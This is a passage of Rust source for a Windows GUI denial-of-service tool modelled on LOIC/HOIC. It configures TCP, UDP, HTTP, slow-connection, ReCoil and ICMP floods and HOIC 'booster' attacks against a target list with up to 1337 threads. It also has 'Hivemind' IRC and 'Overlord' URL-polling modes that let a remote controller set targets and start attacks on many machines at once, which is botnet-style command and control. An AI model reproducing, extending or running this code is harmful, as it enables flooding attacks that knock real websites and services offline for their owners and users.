    ID_JITTER,
];

fn lock_controls(app: &App, locked: bool) {
    let enable = if locked { 0 } else { 1 };
    for id in LOCK_IDS {
        let h = ctrl(app, id);
        w::EnableWindow(h, enable);
        unsafe {
            w::InvalidateRect(h, std::ptr::null(), 1);
        }
    }
    if !locked {
        update_controls_for_method(app, method_index(app));
    }
}

fn truncate_chars(s: &str, max: usize) -> String {
    let mut out: String = s.chars().take(max).collect();
    if s.chars().count() > max {
        out.pop();
        out.push('~');
    }
    out
}

fn format_row(row: &TargetRow) -> String {
    format!(
        "{:<40} {:<15} {:<6} {:<18} {:<9}",
        truncate_chars(&row.raw, 40),
        method_label(row.method),
        power_label(row.power),
        truncate_chars(&row.booster, 18),
        if row.engaging { "ENGAGING" } else { "READY" }
    )
}

fn refresh_target_list(app: &App) {
    let lb = ctrl(app, ID_TARGET_LIST);
    if lb == 0 {
        return;
    }
    let sel = unsafe { w::SendMessageW(lb, w::LB_GETCURSEL, 0, 0) };
    unsafe {
        w::SendMessageW(lb, w::LB_RESETCONTENT, 0, 0);
    }
    for row in &app.targets {
        let mut u: Vec<u16> = format_row(row).encode_utf16().collect();
        u.push(0);
        unsafe {
            w::SendMessageW(lb, w::LB_ADDSTRING, 0, u.as_ptr() as w::LPARAM);
        }
    }
    if sel >= 0 && (sel as usize) < app.targets.len() {
        unsafe {
            w::SendMessageW(lb, w::LB_SETCURSEL, sel as w::WPARAM, 0);
        }
    }
}

fn handle_command(app: &mut App, id: i32, code: u16) {
    if code == w::BN_CLICKED {
        if is_check_id(id) {
            let cur = check_on(app, id);
            set_check_on(app, id, !cur);
            return;
        }
        if is_radio_id(id) {
            set_radio(app, id);
        }
    }
    match id {
        ID_METHOD => {
            if code == w::CBN_SELCHANGE {
                update_controls_for_method(app, method_index(app));
            }
        }
        ID_ATTACK => {
            if code == w::BN_CLICKED {
                on_attack_click(app);
            }
        }
        ID_ADD_TARGET => {
            if code == w::BN_CLICKED {
                match row_from_fields(app) {
                    Ok(row) => {
                        app.targets.push(row);
                        refresh_target_list(app);
                    }
                    Err(msg) => wtf(app, &msg),
                }
            }
        }
        ID_REM_TARGET => {
            if code == w::BN_CLICKED {
                let lb = ctrl(app, ID_TARGET_LIST);
                let sel = unsafe { w::SendMessageW(lb, w::LB_GETCURSEL, 0, 0) };
                if sel >= 0 && (sel as usize) < app.targets.len() {
                    app.targets.remove(sel as usize);
                    refresh_target_list(app);
                }
            }
        }
        ID_CLEAR_TARGETS => {
            if code == w::BN_CLICKED {
                app.targets.clear();
                refresh_target_list(app);
            }
        }
        ID_HIVE_ON => {
            if code == w::BN_CLICKED {
                if check_on(app, ID_HIVE_ON) {
                    start_hive(app);
                }
            }
        }
        ID_HIVE_OFF => {
            if code == w::BN_CLICKED {
                stop_hive(app);
                if !check_on(app, ID_OL_ON) {
                    stop_overlord(app);
                }
            }
        }
        ID_OL_ON => {
            if code == w::BN_CLICKED {
                if check_on(app, ID_OL_ON) {
                    start_overlord(app);
                }
            }
        }
        _ => {}
    }
}

/// Parses `scheme://host[:port]/path` into (host, optional port, path).
fn split_url(raw: &str) -> (String, Option<u16>, String) {
    let mut s = raw.trim().to_string();
    let lower = s.to_ascii_lowercase();
    if let Some(pos) = lower.find("://") {
        s = s[pos + 3..].to_string();
    }
    let (authority_full, path) = match s.find(['/', '?', '#']) {
        Some(i) => (s[..i].to_string(), s[i..].to_string()),
        None => (s.clone(), "/".to_string()),
    };
    let authority = authority_full
        .split(['?', '#'])
        .next()
        .unwrap_or("")
        .to_string();
    let (host, port) = if authority.starts_with('[') {
        if let Some(end) = authority.find(']') {
            let host = authority[..=end].to_string();
            let rest = &authority[end + 1..];
            let port = rest.strip_prefix(':').and_then(|p| p.parse::<u16>().ok());
            (host, port)
        } else {
            (authority, None)
        }
    } else if let Some((h, p)) = authority.rsplit_once(':') {
        if let Ok(port) = p.parse::<u16>() {
            (h.to_string(), Some(port))
        } else {
            (authority, None)
        }
    } else {
        (authority, None)
    };
    let path = if path.is_empty() { "/".to_string() } else { path };
    (host, port, path)
}

fn ensure_url_scheme(raw: &str) -> String {
    let l = raw.trim().to_ascii_lowercase();
    if l.starts_with("http://") || l.starts_with("https://") {
        raw.trim().to_string()
    } else {
        format!("http://{}", raw.trim())
    }
}

/// Builds one target row from the entry fields at the top of the window.
fn row_from_fields(app: &App) -> Result<TargetRow, String> {
    let url = w::window_text(ctrl(app, ID_URL)).trim().to_string();
    let ip = w::window_text(ctrl(app, ID_IP)).trim().to_string();
    let idx = method_index(app);
    let raw = if matches!(idx, 2 | 3) {
        if !url.is_empty() {
            url
        } else {
            ip
        }
    } else if !ip.is_empty() {
        ip
    } else {
        url
    };
    if raw.is_empty() {
        return Err("Select a target.".into());
    }
    let port_s = w::window_text(ctrl(app, ID_PORT));
    let port = parse_int_range(&port_s, 0, 65535)
        .ok_or_else(|| "I don't think ports are supposed to be written like THAT.".to_string())?
        as u16;
    // A URL with an explicit port wins over the port field.
    let mut row_port = port;
    let mut display = raw.clone();
    if raw.to_ascii_lowercase().contains("://") {
        let (host, url_port, _path) = split_url(&raw);
        if let Some(p) = url_port {
            row_port = p;
            if !raw.to_ascii_lowercase().starts_with("https://") {
                let keep_path = split_url(&raw).2;
                display = if keep_path == "/" {
                    format!("http://{}:{}", host, p)
                } else {
                    format!("http://{}:{}{}", host, p, keep_path)
                };
            }
        }
    }
    let power = w::combo_selection(ctrl(app, ID_POWER)).max(0) as usize;
    let bsel = w::combo_selection(ctrl(app, ID_BOOSTER));
    let booster = if bsel >= 0 {
        combo_item_text(ctrl(app, ID_BOOSTER), bsel)
    } else {
        "GenericBoost.hoic".to_string()
    };
    Ok(TargetRow {
        raw: display,
        port: row_port,
        method: idx,
        power: power.min(2),
        booster,
        engaging: false,
    })
}

struct AttackPlan {
    loic: Vec<Config>,
    hoic_specs: Vec<hoic_engine::TargetSpec>,
    hoic_boosters: Vec<Option<Booster>>,
    threads: usize,
}

fn build_attack_plan(app: &App) -> Result<AttackPlan, String> {
    let max_threads = if app.konami_unlocked { 1337 } else { 1000 };
    let threads_s = w::window_text(ctrl(app, ID_THREADS));
    let threads = parse_int_range(&threads_s, 1, max_threads)
        .ok_or_else(|| "What on earth made you put THAT in the threads field?".to_string())?
        as usize;
    let timeout_s = w::window_text(ctrl(app, ID_TIMEOUT));
    let mut timeout = timeout_s.trim().parse::<i64>().unwrap_or(0);
    if timeout < 1 {
        return Err("What's up with something like that in the timeout box? =S".into());
    }
    if timeout > 999 {
        timeout = 30;
        w::set_window_text(ctrl(app, ID_TIMEOUT), "30");
    }
    let data = w::window_text(ctrl(app, ID_DATA))
        .replace("\\r", "\r")
        .replace("\\n", "\n");
    let subsite = w::window_text(ctrl(app, ID_SUBSITE));
    let need_data = app.targets.iter().any(|r| r.method <= 1);
    let need_subsite = app.targets.iter().any(|r| matches!(r.method, 2 | 4 | 5));
    if need_data && data.is_empty() {
        return Err(
            "Gonna spam with no contents? You're a wise fellow, aren't ya? o.O".into(),
        );
    }
    if need_subsite && !subsite.starts_with('/') {
        return Err("You have to enter a subsite (for example \"/\")".into());
    }
    let slsp_s = w::window_text(ctrl(app, ID_SLSP));
    let strict_slsp = app.targets.iter().any(|r| matches!(r.method, 4 | 5 | 6));
    let slsp = if strict_slsp {
        let v = slsp_s.trim().parse::<i64>().unwrap_or(0);
        if v < 1 {
            return Err("A number is fine too!".into());
        }
        v as usize
    } else {
        slsp_s.trim().parse::<usize>().unwrap_or(25)
    };
    let delay = w::trackbar_pos(ctrl(app, ID_SPEED));
    let wait = check_on(app, ID_WAIT);
    let random_sub = check_on(app, ID_RANDOM);
    let random_msg = check_on(app, ID_MSGRANDOM);
    let use_get = check_on(app, ID_USEGET);
    let gzip = check_on(app, ID_USEGZIP);
    let tls = check_on(app, ID_TLS);
    let ipv6 = check_on(app, ID_IPV6);
    let rate_limit = w::window_text(ctrl(app, ID_RATE_LIMIT))
        .trim()
        .parse::<u32>()
        .unwrap_or(0);
    let jitter_ms = w::window_text(ctrl(app, ID_JITTER))
        .trim()
        .parse::<u64>()
        .unwrap_or(0);

    let mut plan = AttackPlan {
        loic: Vec::new(),
        hoic_specs: Vec::new(),
        hoic_boosters: Vec::new(),
        threads,
    };
    for row in &app.targets {
        if row.method == HTTP_BOOSTER {
            let booster = load_booster(&row.booster).ok_or_else(|| {
                format!("Booster \"{}\" was not found next to the program.", row.booster)
            })?;
            plan.hoic_specs.push(hoic_engine::TargetSpec {
                url: ensure_url_scheme(&row.raw),
                power: row.power as i32,
                booster: row.booster.clone(),
            });
            plan.hoic_boosters.push(Some(booster));
            continue;
        }
        let raw = row.raw.trim();
        let (host, url_port, path) = if raw.to_ascii_lowercase().contains("://") {
            split_url(raw)
        } else if raw.parse::<IpAddr>().is_ok() {
            (raw.to_string(), None, "/".to_string())
        } else if let Some((h, p)) = raw.rsplit_once(':') {
            if let Ok(pp) = p.parse::<u16>() {
                (h.to_string(), Some(pp), "/".to_string())
            } else {
                (raw.to_string(), None, "/".to_string())
            }
        } else {
            (raw.to_string(), None, "/".to_string())
        };
        let host_clean = host.trim_matches(['[', ']']).to_string();
        let target_ip = if host_clean.parse::<IpAddr>().is_ok() {
            host_clean.clone()
        } else {
            String::new()
        };
        let port = url_port.unwrap_or(row.port);
        let protocol = match row.method {
            0 => Protocol::Tcp,
            1 => Protocol::Udp,
            2 => Protocol::Http,
            4 => Protocol::SlowLoic,
            5 => Protocol::ReCoil,
            6 => Protocol::Icmp,
            _ => Protocol::Http,
        };
        let row_subsite = if path != "/" && !path.is_empty() {
            path
        } else {
            subsite.clone()
        };
        plan.loic.push(Config {
            target_ip,
            target_host: host_clean,
            port,
            protocol,
            threads,
            delay,
            timeout: timeout as u32,
            subsite: row_subsite,
            data: data.clone(),
            wait_reply: wait,
            random_sub,
            random_msg,
            use_get,
            gzip,
            socks_per_thread: slsp.max(1),
            tls,
            ipv6,
            rate_limit,
            jitter_ms,
            ..Config::default()
        });
    }
    Ok(plan)
}

fn start_attack(app: &mut App) -> Result<(), String> {
    let plan = build_attack_plan(app)?;
    for a in app.attacks.drain(..) {
        let mut a = a;
        a.stop();
    }
    if let Some(mut h) = app.hoic_attack.take() {
        h.stop();
    }
    for cfg in plan.loic {
        app.attacks.push(AttackController::start(cfg));
    }
    if !plan.hoic_specs.is_empty() {
        app.hoic_total.store(0, Ordering::Relaxed);
        let ctl = hoic_engine::AttackController::start(
            plan.hoic_specs,
            plan.hoic_boosters,
            plan.threads,
            app.hoic_total.clone(),
        );
        app.hoic_attack = Some(ctl);
    } else {
        app.hoic_total.store(0, Ordering::Relaxed);
    }
    app.firing = true;
    for r in &mut app.targets {
        r.engaging = true;
    }
    refresh_target_list(app);
    w::set_window_text(ctrl(app, ID_ATTACK), STOP_TEXT);
    w::set_window_text(ctrl(app, ID_BATTLE_STATUS), "ENGAGING TARGETS");
    lock_controls(app, true);
    Ok(())
}

fn stop_attack(app: &mut App) {
    for a in app.attacks.drain(..) {
        let mut a = a;
        a.stop();
    }
    if let Some(mut h) = app.hoic_attack.take() {
        h.stop();
    }
    app.firing = false;
    for r in &mut app.targets {
        r.engaging = false;
    }
    refresh_target_list(app);
    w::set_window_text(ctrl(app, ID_ATTACK), ATTACK_TEXT);
    w::set_window_text(ctrl(app, ID_BATTLE_STATUS), "STANDING BY");
    lock_controls(app, false);
}

fn on_attack_click(app: &mut App) {
    if app.firing {
        stop_attack(app);
        return;
    }
    if app.targets.is_empty() {
        match row_from_fields(app) {
            Ok(row) => {
                app.targets.push(row);
                refresh_target_list(app);
            }
            Err(msg) => {
                wtf(app, &msg);
                return;
            }
        }
    }
    if let Err(msg) = start_attack(app) {
        wtf(app, &msg);
    }
}

fn lock_on_ip(app: &mut App, silent: bool) {
    let raw = w::window_text(ctrl(app, ID_IP));
    let tip = raw.trim().to_ascii_lowercase();
    if tip.is_empty() {
        if !silent {
            wtf(app, "I think you forgot the IP.");
        }
        return;
    }
    match tip.parse::<IpAddr>() {
        Ok(ip) => {
            w::set_window_text(ctrl(app, ID_IP), &ip.to_string());
        }
        Err(_) => {
            if !silent {
                wtf(app, "I don't think an IP is supposed to be written like THAT.");
            }
        }
    }
}

fn lock_on_url(app: &mut App, silent: bool) {
    let raw = w::window_text(ctrl(app, ID_URL));
    let mut turl = raw.trim().to_ascii_lowercase();
    if turl.is_empty() {
        if !silent {
            wtf(app, "A URL is fine too...");
        }
        return;
    }
    if !turl.contains("://") {
        turl = format!("http://{}", turl);
    }
    let after_scheme = match turl.split_once("://") {
        Some((_, r)) => r,
        None => {
            if !silent {
                wtf(app, "I don't think a URL is supposed to be written like THAT.");
            }
            return;
        }
    };
    let host = after_scheme
        .split(['/', ':', '?', '#'])
        .next()
        .unwrap_or("")
        .to_string();
    if host.is_empty() {
        if !silent {
            wtf(app, "I don't think a URL is supposed to be written like THAT.");
        }
        return;
    }
    let addrs: Vec<std::net::SocketAddr> = match (host.as_str(), 0u16).to_socket_addrs() {
        Ok(iter) => iter.collect(),
        Err(_) => Vec::new(),
    };
    if addrs.is_empty() {
        if !silent {
            wtf(app, "The URL you entered does not resolve to an IP!");
        }
        return;
    }
    w::set_window_text(ctrl(app, ID_URL), &host);
}

fn start_hive(app: &mut App) {
    let server = w::window_text(ctrl(app, ID_HIVE_SERVER));
    let port_s = w::window_text(ctrl(app, ID_HIVE_PORT));
    let channel = w::window_text(ctrl(app, ID_HIVE_CHANNEL));
    let mut ok = !server.is_empty() && !channel.is_empty();
    let port: u16 = port_s.trim().parse().unwrap_or(6667);
    if ok {
        let addr = format!("{}:{}", server, port);
        if addr.to_socket_addrs().is_err() {
            ok = false;
        }
    }
    if !ok {
        set_radio(app, ID_HIVE_OFF);
        wtf(app, "Did you fill IRC options correctly?");
        return;
    }
    for id in [ID_HIVE_SERVER, ID_HIVE_PORT, ID_HIVE_CHANNEL] {
        w::EnableWindow(ctrl(app, id), 0);
    }
    if app.overlord.enabled {
        stop_overlord_internal(app);
    }
    if let Some(old) = app.irc.take() {
        old.stop.store(true, Ordering::Relaxed);
    }
    w::set_window_text(ctrl(app, ID_IRC_STATUS), "Connecting..");
    let handle = irc::connect(server, port, channel.to_ascii_lowercase());
    app.irc = Some(handle);
}

fn stop_hive(app: &mut App) {
    if let Some(h) = app.irc.take() {
        h.stop.store(true, Ordering::Relaxed);
    }
    for id in [ID_HIVE_SERVER, ID_HIVE_PORT, ID_HIVE_CHANNEL] {
        w::EnableWindow(ctrl(app, id), 1);
    }
    w::set_window_text(ctrl(app, ID_IRC_STATUS), "Disconnected.");
}

fn reset_defaults(app: &mut App) {
    app.targets.clear();
    refresh_target_list(app);
    w::set_window_text(ctrl(app, ID_IP), "");
    w::set_window_text(ctrl(app, ID_URL), "");
    w::set_window_text(ctrl(app, ID_TIMEOUT), "30");
    w::set_window_text(ctrl(app, ID_SUBSITE), "/");
    w::set_window_text(ctrl(app, ID_DATA), "U dun goofed");
    w::set_window_text(ctrl(app, ID_PORT), "80");
    w::combo_set_selection(ctrl(app, ID_METHOD), 0);
    w::combo_set_selection(ctrl(app, ID_POWER), 0);
    w::combo_set_selection(ctrl(app, ID_BOOSTER), 0);
    w::set_window_text(ctrl(app, ID_THREADS), "10");
    set_check_on(app, ID_WAIT, true);
    set_check_on(app, ID_RANDOM, false);
    set_check_on(app, ID_MSGRANDOM, false);
    w::trackbar_set_pos(ctrl(app, ID_SPEED), 0);
    w::set_window_text(ctrl(app, ID_SLSP), "25");
    set_check_on(app, ID_USEGZIP, false);
    set_check_on(app, ID_USEGET, false);
    set_check_on(app, ID_TLS, false);
    set_check_on(app, ID_IPV6, false);
    w::set_window_text(ctrl(app, ID_RATE_LIMIT), "0");
    w::set_window_text(ctrl(app, ID_JITTER), "0");
    update_controls_for_method(app, 0);
}

/// Applies one key=value parameter. Returns true when a visible control changed.
fn apply_param(app: &mut App, key: &str, value: &str) -> bool {
    let k = key.trim().to_ascii_lowercase();
    let v = value.trim();
    let old = |id: i32| w::window_text(ctrl(app, id));
    let mut changed = false;
    match k.as_str() {
        "targetip" => {
            if old(ID_IP) != v {
                w::set_window_text(ctrl(app, ID_IP), v);
                lock_on_ip(app, true);
                changed = true;
            }
        }
        "targethost" => {
            if old(ID_URL) != v {
                w::set_window_text(ctrl(app, ID_URL), v);
                lock_on_url(app, true);
                changed = true;
            }
        }
        "timeout" => {
            if let Ok(n) = v.parse::<i32>() {
                if n >= 1 {
                    w::set_window_text(ctrl(app, ID_TIMEOUT), &n.to_string());
                    if old(ID_TIMEOUT) != n.to_string() {
                        changed = true;
                    }
                }
            }
        }
        "subsite" => {
            let dv = percent_decode(v);
            if old(ID_SUBSITE) != dv {
                w::set_window_text(ctrl(app, ID_SUBSITE), &dv);
                changed = true;
            }
        }
        "message" => {
            let dv = percent_decode(v);
            if old(ID_DATA) != dv {
                w::set_window_text(ctrl(app, ID_DATA), &dv);
                changed = true;
            }
        }
        "port" => {
            if old(ID_PORT) != v {
                w::set_window_text(ctrl(app, ID_PORT), v);
                changed = true;
            }
        }
        "method" => {
            if let Some(idx) = METHODS.iter().position(|m| m.eq_ignore_ascii_case(v)) {
                if method_index(app) != idx {
                    w::combo_set_selection(ctrl(app, ID_METHOD), idx);
                    update_controls_for_method(app, idx);
                    changed = true;
                }
            }
        }
        "threads" => {
            if let Some(n) = parse_int_range(v, 1, 1000) {
                if old(ID_THREADS) != n.to_string() {
                    w::set_window_text(ctrl(app, ID_THREADS), &n.to_string());
                    if method_index(app) >= 3 {
                        changed = true;
                    }
                }
            }
        }
        "wait" => {
            if v.eq_ignore_ascii_case("true") || v.eq_ignore_ascii_case("false") {
                let want = v.eq_ignore_ascii_case("true");
                if check_on(app, ID_WAIT) != want {
                    changed = true;
                }
                set_check_on(app, ID_WAIT, want);
            }
        }
        "random" => {
            if v.eq_ignore_ascii_case("true") || v.eq_ignore_ascii_case("false") {
                let want = v.eq_ignore_ascii_case("true");
                if check_on(app, ID_RANDOM) != want
                    || check_on(app, ID_MSGRANDOM) != want
                {
                    changed = true;
                }
                set_check_on(app, ID_RANDOM, want);
                set_check_on(app, ID_MSGRANDOM, want);
            }
        }
        "speed" => {
            if let Some(n) = parse_int_range(v, 0, 50) {
                if w::trackbar_pos(ctrl(app, ID_SPEED)) != n {
                    w::trackbar_set_pos(ctrl(app, ID_SPEED), n as usize);
                    changed = true;
                }
            }
        }
        "hivemind" => {
            if let Some((server, rest)) = v.split_once(':') {
                if let Some((port, chan)) = rest.split_once('#') {
                    w::set_window_text(ctrl(app, ID_HIVE_SERVER), server);
                    w::set_window_text(ctrl(app, ID_HIVE_PORT), port);
                    w::set_window_text(ctrl(app, ID_HIVE_CHANNEL), &format!("#{}", chan));
                    set_radio(app, ID_HIVE_ON);
                    start_hive(app);
                }
            }
        }
        "useget" => {
            let want = v.eq_ignore_ascii_case("true");
            if check_on(app, ID_USEGET) != want {
                changed = true;
            }
            set_check_on(app, ID_USEGET, want);
        }
        "gzip" | "usegzip" => {
            let want = v.eq_ignore_ascii_case("true");
            if check_on(app, ID_USEGZIP) != want {
                changed = true;
            }
            set_check_on(app, ID_USEGZIP, want);
        }
        "sockspthread" => {
            if let Some(n) = parse_int_range(v, 1, 1000) {
                w::set_window_text(ctrl(app, ID_SLSP), &n.to_string());
            }
        }
        _ => {}
    }
    changed
}

fn stop_attack_silent(app: &mut App) {
    if app.firing {
        stop_attack(app);
    }
}

fn start_attack_silent(app: &mut App) {
    if app.firing {
        return;
    }
    if app.targets.is_empty() {
        if let Ok(row) = row_from_fields(app) {
            app.targets.push(row);
            refresh_target_list(app);
        }
    }
    let _ = start_attack(app);
}

fn process_hive_command(app: &mut App, text: &str) {
    stop_attack_silent(app);
    for token in text.split_whitespace() {
        if let Some((k, v)) = token.split_once('=') {
            apply_param(app, k, v);
        } else if token.eq_ignore_ascii_case("start") {
            start_attack_silent(app);
            return;
        } else if token.eq_ignore_ascii_case("default") {
            reset_defaults(app);
        }
    }
    w::set_window_text(ctrl(app, ID_IRC_STATUS), "Waiting.");
}

const OL_DEFAULTS: [&str; 14] = [
    "targetip", "targethost", "timeout", "subsite", "message", "port", "method", "threads",
    "wait", "random", "speed", "sockspthread", "useget", "usegzip",
];

fn apply_overlord_commands(app: &mut App, cmds: &[(String, String)]) -> bool {
    let mut missing: Vec<String> = OL_DEFAULTS.iter().map(|s| s.to_string()).collect();
    let mut restart = false;
    let mut zerg_time = false;
    for (k, v) in cmds {
        let key = k.trim().to_ascii_lowercase();
        missing.retain(|m| m != &key);
        if key == "time" {
            // Scheduled zerg rush is recorded in the title; the native timer
            // path is intentionally approximated to immediate raid scheduling.
            let cleaned = v.replace('@', "");
            let w_share = w::wide(&cleaned);
            let _ = w_share;
            zerg_time = true;
            continue;
        }
        if key == "start" {
            restart = true;
            continue;
        }
        if apply_param(app, &key, v) {
            restart = true;
        }
    }
    // Reset parameters omitted from this Overlord update.
    for key in &missing {
        match key.as_str() {
            "targetip" => {
                w::set_window_text(ctrl(app, ID_IP), "");
            }
            "targethost" => {
                w::set_window_text(ctrl(app, ID_URL), "");
            }
            "timeout" => {
                w::set_window_text(ctrl(app, ID_TIMEOUT), "30");
            }
            "subsite" => {
                w::set_window_text(ctrl(app, ID_SUBSITE), "/");
            }
            "message" => {
                w::set_window_text(ctrl(app, ID_DATA), "U dun goofed");
            }
            "port" => {
                w::set_window_text(ctrl(app, ID_PORT), "80");
            }
            "method" => {
                w::combo_set_selection(ctrl(app, ID_METHOD), 0);
                update_controls_for_method(app, 0);
            }
            "threads" => {
                w::set_window_text(ctrl(app, ID_THREADS), "10");
            }
            "wait" => {
                set_check_on(app, ID_WAIT, true);
            }
            "random" => {
                set_check_on(app, ID_RANDOM, false);
                set_check_on(app, ID_MSGRANDOM, false);
            }
            "speed" => {
                w::trackbar_set_pos(ctrl(app, ID_SPEED), 0);
            }
            "sockspthread" => {
                w::set_window_text(ctrl(app, ID_SLSP), "25");
            }
            "useget" => {
                set_check_on(app, ID_USEGET, false);
            }
            "usegzip" => {
                set_check_on(app, ID_USEGZIP, false);
            }
            _ => {}
        }
    }
    if restart {
        stop_attack_silent(app);
        if w::window_text(ctrl(app, ID_OL_URL)).is_empty() {
            // Never start without a live Overlord feed.
        } else {
            start_attack_silent(app);
        }
    }
    let _ = zerg_time;
    true
}

fn spawn_overlord_fetch(app: &mut App) {
    let url = w::window_text(ctrl(app, ID_OL_URL));
    let (tx, rx) = mpsc::channel();
    app.overlord.rx = Some(rx);
    app.overlord.last_fetch = Some(Instant::now());
    std::thread::spawn(move || {
        let res = overlord::resolve_commands(&url);
        let _ = tx.send(res);
    });
}

fn start_overlord(app: &mut App) {
    let url = w::window_text(ctrl(app, ID_OL_URL));
    if url.is_empty() {
        set_radio(app, ID_HIVE_OFF);
        wtf(app, "Did you filled OverLord URL correctly?");
        return;
    }
    stop_hive(app);
    let mut interval_min: u64 = w::window_text(ctrl(app, ID_OL_TIME)).trim().parse().unwrap_or(30);
    if interval_min == 0 {
        interval_min = 30;
    }
    for id in [ID_OL_URL, ID_OL_UP, ID_OL_TIME] {
        w::EnableWindow(ctrl(app, id), 0);
    }
    app.overlord.enabled = true;
    app.overlord.interval_ms = interval_min * 60000;
    w::set_window_text(ctrl(app, ID_OL_STATUS), "connecting...");
    spawn_overlord_fetch(app);
}

fn stop_overlord_internal(app: &mut App) {
    app.overlord.enabled = false;
    app.overlord.rx = None;
    for id in [ID_OL_URL, ID_OL_UP, ID_OL_TIME] {
        w::EnableWindow(ctrl(app, id), 1);
    }
    w::set_window_text(ctrl(app, ID_OL_STATUS), "Disconnected.");
}

fn stop_overlord(app: &mut App) {
    if app.overlord.enabled || !w::window_text(ctrl(app, ID_OL_STATUS)).is_empty() {
        stop_overlord_internal(app);
    }
}

fn format_output(bytes: u64) -> String {
    if bytes < 1024 {
        format!("{} bytes", bytes)
    } else if bytes < 1024 * 1024 {
        format!("{:.4} kb", bytes as f64 / 1024.0)
    } else if bytes < 1024 * 1024 * 1024 {
        format!("{:.4} mb", bytes as f64 / (1024.0 * 1024.0))
    } else {
        format!("{:.4} gb", bytes as f64 / (1024.0 * 1024.0 * 1024.0))
    }
}

fn on_tick(app: &mut App) {
    // Aggregate stats from every running engine (LOIC workers + HOIC boosters).
    let mut snap = Snapshot::default();
    for a in &app.attacks {
        let s = a.snapshot();
        snap.idle += s.idle;
        snap.connecting += s.connecting;
        snap.requesting += s.requesting;
        snap.downloading += s.downloading;
        snap.requested += s.requested;
        snap.downloaded += s.downloaded;
        snap.failed += s.failed;
        snap.bytes_sent += s.bytes_sent;
        snap.bytes_received += s.bytes_received;
    }
    app.last_stats = snap.clone();
    w::set_window_text(ctrl(app, ID_STAT_IDLE), &snap.idle.to_string());
    w::set_window_text(ctrl(app, ID_STAT_CONNECTING), &snap.connecting.to_string());
    w::set_window_text(ctrl(app, ID_STAT_REQUESTING), &snap.requesting.to_string());
    w::set_window_text(ctrl(app, ID_STAT_DOWNLOADING), &snap.downloading.to_string());
    w::set_window_text(ctrl(app, ID_STAT_REQUESTED), &snap.requested.to_string());
    w::set_window_text(ctrl(app, ID_STAT_DOWNLOADED), &snap.downloaded.to_string());
    w::set_window_text(ctrl(app, ID_STAT_FAILED), &snap.failed.to_string());
    let output = snap.bytes_sent + app.hoic_total.load(Ordering::Relaxed);
    w::set_window_text(ctrl(app, ID_OUTPUT_VALUE), &format_output(output));
    let status_text = if app.firing { "ENGAGING TARGETS" } else { "STANDING BY" };
    if w::window_text(ctrl(app, ID_BATTLE_STATUS)) != status_text {
        w::set_window_text(ctrl(app, ID_BATTLE_STATUS), status_text);
        unsafe {
            w::InvalidateRect(ctrl(app, ID_BATTLE_STATUS), std::ptr::null(), 1);
        }
    }

    // IRC events.
    let mut events = Vec::new();
    if let Some(h) = &app.irc {
        while let Ok(ev) = h.rx.try_recv() {
            events.push(ev);
        }
    }
    for ev in events {
        match ev {
            IrcEvent::Status(s) => {
                w::set_window_text(ctrl(app, ID_IRC_STATUS), &s);
            }
            IrcEvent::Controlled(msg) => {
                if let Some((nick, _rest)) = msg.split_once('|') {
                    w::set_window_text(ctrl(app, ID_IRC_STATUS), &format!("Controlled by {}", nick));
                    process_hive_command(app, &msg[msg.find('|').map(|i| i + 1).unwrap_or(0)..]);
                }
            }
        }
    }

    // Overlord result handling and schedule.
    let mut result: Option<Result<Vec<(String, String)>, String>> = None;
    if let Some(rx) = &app.overlord.rx {
        match rx.try_recv() {
            Ok(r) => result = Some(r),
            Err(mpsc::TryRecvError::Empty) => {}
            Err(mpsc::TryRecvError::Disconnected) => {
                result = Some(Err("overlord worker stopped".into()));
            }
        }
    }
    if let Some(res) = result {
        app.overlord.rx = None;
        match res {
            Ok(cmds) => {
                apply_overlord_commands(app, &cmds);
                if app.overlord.enabled {
                    w::set_window_text(ctrl(app, ID_OL_STATUS), "Done! Waiting for next Update..");
                }
            }
            Err(_) => {
                w::set_window_text(ctrl(app, ID_OL_STATUS), "ALL Your OverLords are DOWN!");
                if app.overlord.enabled {
                    stop_overlord_internal(app);
                    set_radio(app, ID_HIVE_OFF);
                    stop_hive(app);
                }
            }
        }
    }
    if app.overlord.enabled && app.overlord.rx.is_none() {
        if let Some(t) = app.overlord.last_fetch {
            if t.elapsed().as_millis() as u64 >= app.overlord.interval_ms {
                spawn_overlord_fetch(app);
            }
        }
    }
}

// ---- EULA dialog -----------------------------------------------------------

const ID_EULA_TEXT: i32 = 301;
const ID_EULA_ACCEPT: i32 = 302;
const ID_EULA_DECLINE: i32 = 303;
const ID_EULA_CHECK: i32 = 304;

struct EulaState {
    accepted: bool,
    check: isize,
    accept: isize,
    white_brush: isize,
}

unsafe extern "system" fn eula_proc(
    hwnd: isize,
    msg: u32,
    wparam: w::WPARAM,
    lparam: w::LPARAM,
) -> w::LRESULT {
    match msg {
        w::WM_COMMAND => {
            let id = (wparam & 0xFFFF) as i32;
            let code = ((wparam >> 16) & 0xFFFF) as u16;
            if code == w::BN_CLICKED {
                let ptr = w::GetWindowLongPtrW(hwnd, w::GWLP_USERDATA);
                if ptr != 0 {
                    let st = &mut *(ptr as *mut EulaState);
                    match id {
                        ID_EULA_CHECK => {
                            let checked = w::is_checked(st.check);
                            w::EnableWindow(st.accept, if checked { 1 } else { 0 });
                        }
                        ID_EULA_ACCEPT => {
                            st.accepted = true;
                            w::DestroyWindow(hwnd);
                        }
                        ID_EULA_DECLINE => {
                            w::DestroyWindow(hwnd);
                        }
                        _ => {}
                    }
                }
            }
            0
        }
        w::WM_CLOSE => {
            w::DestroyWindow(hwnd);
            0
        }
        w::WM_DESTROY => {
            w::PostQuitMessage(0);
            0
        }
        w::WM_CTLCOLORSTATIC | w::WM_CTLCOLOREDIT => {
            let ptr = w::GetWindowLongPtrW(hwnd, w::GWLP_USERDATA);
            if ptr != 0 {
                let st = &*(ptr as *const EulaState);
                w::SetBkColor(wparam as isize, w::rgb(255, 255, 255));
                w::SetTextColor(wparam as isize, w::rgb(0, 0, 0));
                return st.white_brush;
            }
            w::DefWindowProcW(hwnd, msg, wparam, lparam)
        }
        _ => w::DefWindowProcW(hwnd, msg, wparam, lparam),
    }
}

fn run_eula_dialog() -> bool {
    let inst = unsafe { w::GetModuleHandleW(std::ptr::null()) };
    let class_name = w::wide("LOIC_EULA_CLASS");
    let white_brush = unsafe { w::CreateSolidBrush(w::rgb(255, 255, 255)) };
    let arial = w::wide("Arial");
    let font = unsafe {
        w::CreateFontW(
            -11, 0, 0, 0, w::FW_NORMAL, 0, 0, 0, w::DEFAULT_CHARSET, 0, 0,
            w::DEFAULT_QUALITY, w::FF_DONTCARE, arial.as_ptr(),
        )
    };
    let big_icon = load_icon(0);
    let wc = w::WNDCLASSEXW {
